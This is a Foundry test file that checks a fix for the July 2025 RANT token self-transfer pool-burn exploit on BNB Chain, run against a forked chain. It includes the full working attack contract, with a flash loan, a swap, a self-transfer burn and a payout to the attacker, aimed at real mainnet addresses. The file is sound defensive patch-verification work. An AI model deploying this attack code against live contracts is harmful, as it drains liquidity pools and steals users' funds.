// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the RANT token (July 2025) self-transfer pool burn.
//
// The fix (patch/fix.diff): RANTToken._sellBurnLiquidityPairTokens() no longer moves
// seller-sized RANT out of the RANT/WBNB pair (90% to 0xdead, 10% to rant_node) and no
// longer sync()s the pair before the sale. A self-transfer still sells through
// rant_center.sell_rant(), but into the pair's real reserves. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-07-RANTToken_exp --match-path test/RANTToken_patch.sol -vv

address constant P_RANT = 0xc321AC21A07B3d593B269AcdaCE69C3762CA2dd0;
address constant P_WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant P_PANCAKE_V3_POOL = 0x172fcD41E0913e95784454622d1c3724f546f849;
address constant P_PANCAKE_ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant P_CAKE_LP = 0x42A93C3aF7Cb1BBc757dd2eC4977fd6D7916Ba1D;
address constant P_BNB_EVE = 0xD3b0d838cCCEAe7ebF1781D11D1bB741DB7Fe1A7;

interface IRANTOrigin {
    function balanceOfOrigin(address account) external view returns (uint256);
}

/// The DeFiHackLabs attack from test/RANTToken_exp.sol (AttackContract), unchanged apart
/// from its name, so it can run against both versions from this file.
contract RANTAttacker {
    address attacker;
    uint256 borrowAmount = 2_813_769_505_544_453_342_436;

    constructor() {
        attacker = msg.sender;
    }

    function start() public {
        IPancakeV3PoolActions(P_PANCAKE_V3_POOL).flash(
            address(this), 0, borrowAmount, hex"00000000000000000000000000000000000000000000009888e5694d8ba9c4e4"
        );
    }

    function pancakeV3FlashCallback(uint256, uint256 fee1, bytes calldata) external {
        IWBNB(payable(P_WBNB)).approve(P_PANCAKE_ROUTER, type(uint256).max);
        IPancakePair(P_CAKE_LP).swap(
            0,
            96_605_739_642_631_517_916_080_650,
            address(this),
            hex"00000000000000000000000000000000000000000000009888e5694d8ba9c4e4"
        );

        IERC20(P_RANT).transfer(P_RANT, 10_733_970_071_403_501_990_675_973);

        IWBNB(payable(P_WBNB)).deposit{value: address(this).balance}();
        IWBNB(payable(P_WBNB)).transfer(P_PANCAKE_V3_POOL, borrowAmount + fee1);

        uint256 withdraw = IWBNB(payable(P_WBNB)).balanceOf(address(this));
        IWBNB(payable(P_WBNB)).withdraw(withdraw);

        (bool success,) = payable(P_BNB_EVE).call{value: 0.1 ether}("");
        (bool success2,) = payable(attacker).call{value: address(this).balance}("");
        success;
        success2;
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        IWBNB(payable(P_WBNB)).transfer(P_CAKE_LP, borrowAmount);
    }

    receive() external payable {}
}

contract RANTTokenPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xc321ac21a07b3d593b269acdace69c3762ca2dd0.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 52_974_382 - 1);
        vm.label(P_RANT, "RANT");
        vm.label(P_WBNB, "WBNB");
        vm.label(P_PANCAKE_V3_POOL, "PancakeV3Pool");
        vm.label(P_PANCAKE_ROUTER, "PancakeSwap: Router v2");
        vm.label(P_CAKE_LP, "0x42a9_Cake-LP");
    }

    receive() external payable {}

    function _applyPatch() internal {
        vm.etch(P_RANT, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The fork state already has code at this test contract's first CREATE address
    /// (CreateCollision), so the attacker is deployed with CREATE2 and a fixed salt.
    function _deployAttacker() internal returns (RANTAttacker) {
        return new RANTAttacker{salt: keccak256("RANTToken_patch")}();
    }

    function _pairWbnb() internal view returns (uint256) {
        return IERC20(P_WBNB).balanceOf(P_CAKE_LP);
    }

    /// Control: on the original code the same attack drains the pair's WBNB.
    function test_vulnerable_exploitDrainsPool() public {
        vm.deal(address(this), 0);
        uint256 pairBefore = _pairWbnb();
        RANTAttacker attacker = _deployAttacker();
        attacker.start();
        emit log_named_decimal_uint("vulnerable: pair WBNB before", pairBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", _pairWbnb(), 18);
        emit log_named_decimal_uint("vulnerable: attacker profit (BNB)", address(this).balance, 18);
        assertGt(address(this).balance, 300 ether, "vulnerable RANT: attacker should net > 300 BNB");
        assertLt(_pairWbnb(), 1 ether, "vulnerable RANT: pair WBNB should be drained");
    }

    /// The patched token: the same attack cannot repay its flash loan, so the whole
    /// transaction reverts and the pair keeps its WBNB.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        vm.deal(address(this), 0);
        uint256 pairBefore = _pairWbnb();
        (uint112 r0Before, uint112 r1Before,) = IPancakePair(P_CAKE_LP).getReserves();
        RANTAttacker attacker = _deployAttacker();
        vm.expectRevert(bytes(""));
        attacker.start();
        (uint112 r0After, uint112 r1After,) = IPancakePair(P_CAKE_LP).getReserves();
        emit log_named_decimal_uint("patched: pair WBNB before", pairBefore, 18);
        emit log_named_decimal_uint("patched: pair WBNB after", _pairWbnb(), 18);
        emit log_named_decimal_uint("patched: attacker profit (BNB)", address(this).balance, 18);
        assertEq(address(this).balance, 0, "attacker must not profit");
        assertEq(_pairWbnb(), pairBefore, "pair WBNB must be untouched");
        assertEq(uint256(r0After), uint256(r0Before), "WBNB reserve unchanged");
        assertEq(uint256(r1After), uint256(r1Before), "RANT reserve unchanged");
    }
    /// The token still works for an honest holder: selling RANT with the self-transfer goes
    /// through at the pair's real price, and no RANT is taken out of the pair.
    function test_patched_selfTransferSellStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = 1_000_000 ether; // 1M RANT, under 1% of the pair's RANT reserve
        // The token's BNB entry point (buyRant) only serves registered users, so give alice
        // RANT directly.
        deal(P_RANT, alice, amount);
        assertEq(IERC20(P_RANT).balanceOf(alice), amount);

        (uint112 wbnb0, uint112 rant0,) = IPancakePair(P_CAKE_LP).getReserves();
        uint256 deadBefore = IERC20(P_RANT).balanceOf(address(0xdead));
        // Upper bound: the constant-product quote (0.25% fee) for selling ALL of it at once.
        uint256 quote = amount * 9975 * wbnb0 / (uint256(rant0) * 10_000 + amount * 9975);

        vm.prank(alice);
        IERC20(P_RANT).transfer(P_RANT, amount);
        (uint112 wbnb1, uint112 rant1,) = IPancakePair(P_CAKE_LP).getReserves();

        emit log_named_decimal_uint("alice BNB received", alice.balance, 18);
        emit log_named_decimal_uint("constant-product quote for the whole 1M RANT", quote, 18);
        emit log_named_decimal_uint("pair RANT reserve before", rant0, 18);
        emit log_named_decimal_uint("pair RANT reserve after", rant1, 18);
        emit log_named_decimal_uint("pair WBNB reserve before", wbnb0, 18);
        emit log_named_decimal_uint("pair WBNB reserve after", wbnb1, 18);
        // rant_center.sell_rant() sells 36% of the RANT for the seller and hands 55% back.
        uint256 left = IRANTOrigin(P_RANT).balanceOfOrigin(alice);
        emit log_named_decimal_uint("alice RANT handed back by rant_center", left, 18);
        assertLt(left, amount, "alice's RANT went into the sale");
        assertGt(alice.balance, 0, "the sale pays BNB");
        assertLe(alice.balance, quote, "never more than the pair's real price");
        assertGt(uint256(rant1), uint256(rant0), "no RANT burned out of the pair: its reserve grows");
        assertEq(IERC20(P_RANT).balanceOf(address(0xdead)), deadBefore, "nothing moved to 0xdead");
    }
}
